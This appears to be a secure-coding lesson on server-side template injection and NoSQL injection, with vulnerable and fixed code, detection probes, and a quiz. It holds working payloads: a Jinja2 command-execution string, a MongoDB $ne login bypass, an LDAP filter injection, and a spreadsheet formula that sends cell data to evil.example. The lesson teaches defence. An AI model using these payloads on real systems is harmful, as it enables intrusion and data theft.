---
title: Template & NoSQL Injection
minutes: 25
---

Injection isn't only about SQL and shells. Any interpreter that receives user input as **code** can be injected: template engines, NoSQL query languages, LDAP, XPath, expression languages, even spreadsheet formulas. The pattern is always the same, and so is the fix: keep code and data apart.

## Server-side template injection (SSTI)

Template engines (Jinja2, Twig, Freemarker, Handlebars, EJS, Pug…) turn a template plus data into HTML. The bug is when user input becomes part of the **template** instead of the **data**:

```python
# ❌ Flask: the user's name is pasted INTO the template source
@app.route('/hello')
def hello():
    name = request.args.get('name', 'guest')
    return render_template_string('<h1>Hello ' + name + '!</h1>')

# ✅ The template is fixed; name is passed as data and auto-escaped
@app.route('/hello')
def hello():
    return render_template_string('<h1>Hello {{ name }}!</h1>', name=request.args.get('name', 'guest'))
```

Send `name={{7*7}}`. The vulnerable version replies *Hello 49!* The template engine evaluated your expression. From there, in Jinja2, an attacker walks Python's object graph to reach functions that run commands:

```text
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

That's remote code execution from a greeting page.

### Detecting SSTI

Send a polyglot of template syntaxes and look for evaluation:

| Payload | Evaluated by |
| --- | --- |
| `{{7*7}}` → `49` | Jinja2, Twig, Nunjucks, Handlebars-ish |
| `{{7*'7'}}` → `7777777` | Jinja2 (`49` in Twig: this tells them apart) |
| `${7*7}` → `49` | Freemarker, Velocity, JS template literals, Spring EL |
| `<%= 7*7 %>` → `49` | EJS, ERB |
| `#{7*7}` → `49` | Pug, Ruby string interpolation |

```playground A template engine that evaluates code
--- html
<input id="name" size="40" value="{{ 7 * 7 }}"> <button id="go">Greet</button>
<h3 id="out"></h3>
<p>Try: <code>{{ 7 * 7 }}</code>, <code>{{ navigator.userAgent }}</code>, <code>{{ Object.keys(globalThis).length }}</code></p>
--- js
// A tiny "template engine" like many real ones: {{ expr }} is evaluated as JavaScript.
const render = (tpl, data) => tpl.replace(/{{(.*?)}}/g, (_, expr) => new Function(...Object.keys(data), `return (${expr})`)(...Object.values(data)));

document.querySelector('#go').onclick = () => {
  const name = document.querySelector('#name').value;
  // ❌ the input is concatenated into the template
  document.querySelector('#out').textContent = render('Hello ' + name + '!', {});
  // ✅ the template is fixed and the input is data:
  console.log('safe:', render('Hello {{ name }}!', { name }));
};
```

## NoSQL injection

MongoDB queries are JSON objects, so the injection looks different: the attacker sends an **object** where the app expected a **string**.

```js
// ❌ Express with express.json(): req.body.password can be any JSON value
const user = await users.findOne({ email: req.body.email, password: req.body.password });
```

```http
POST /login
Content-Type: application/json

{"email": "admin@shop.lab", "password": {"$ne": null}}
```

The query becomes "email is admin's *and* password is not null", which matches. Login bypassed. Other useful operators:

- `{"$gt": ""}`: anything greater than the empty string
- `{"$regex": "^S"}`: extract a value one character at a time, just like blind SQLi
- `$where` and `$function`: run JavaScript inside the database (disable them)

Form-encoded bodies can do it too: `password[$ne]=x` is parsed into `{ password: { $ne: 'x' } }` by some query-string parsers.

**Fixes:**

- Validate types with a schema (Zod, Joi): `password: z.string().max(128)` rejects objects.
- Cast explicitly: `String(req.body.password)`.
- Use `mongo-sanitize` or Mongoose's `sanitizeFilter: true` to strip `$` keys.
- Never store plaintext passwords anyway: look up by email, then verify the hash in code.

## The same bug, everywhere

| Interpreter | Injected input | Fix |
| --- | --- | --- |
| LDAP | `*)(uid=*))(|(uid=*` | Escape per RFC 4515, or use parameterized filters |
| XPath | `' or '1'='1` | Parameterized XPath / precompiled expressions |
| Spreadsheets (CSV injection) | `=HYPERLINK("http://evil.example?"&A1)` | Prefix cells starting with `= + - @` with `'` on export |
| Log files | `\n[INFO] admin logged in` | Encode newlines; use structured (JSON) logs |
| HTTP headers | `%0d%0aSet-Cookie: x=y` | Reject CR/LF in header values (modern frameworks do) |
| Email headers | `\nBcc: everyone@…` | Use a library's API, not string building |

:::recap The injection rule
Every injection bug has the same shape: **data is concatenated into code, and an interpreter runs it.** The fix is always one of: an API that keeps data and code separate (parameters, argument arrays, template variables), strict type and format validation, or context-correct encoding when neither exists.
:::

```quiz
? A greeting page shows "Hello 49!" when you send name={{7*7}}. What have you found?
- Reflected XSS
+ Server-side template injection: your input is being evaluated as a template
- SQL injection
> The server evaluated the expression, which in most engines leads to remote code execution.

? What does {"password": {"$ne": null}} do to findOne({email, password})?
+ Matches any user with that email whose password isn't null, bypassing the check
- Causes a syntax error
- Searches for the literal string "$ne"
> The attacker supplied an operator object where the app expected a string.

? What single habit prevents SSTI?
- Blocking {{ in input
+ Never building template source from user input; pass input only as template data
- Using a different template engine
> Templates are code. User input should only ever be data.
```
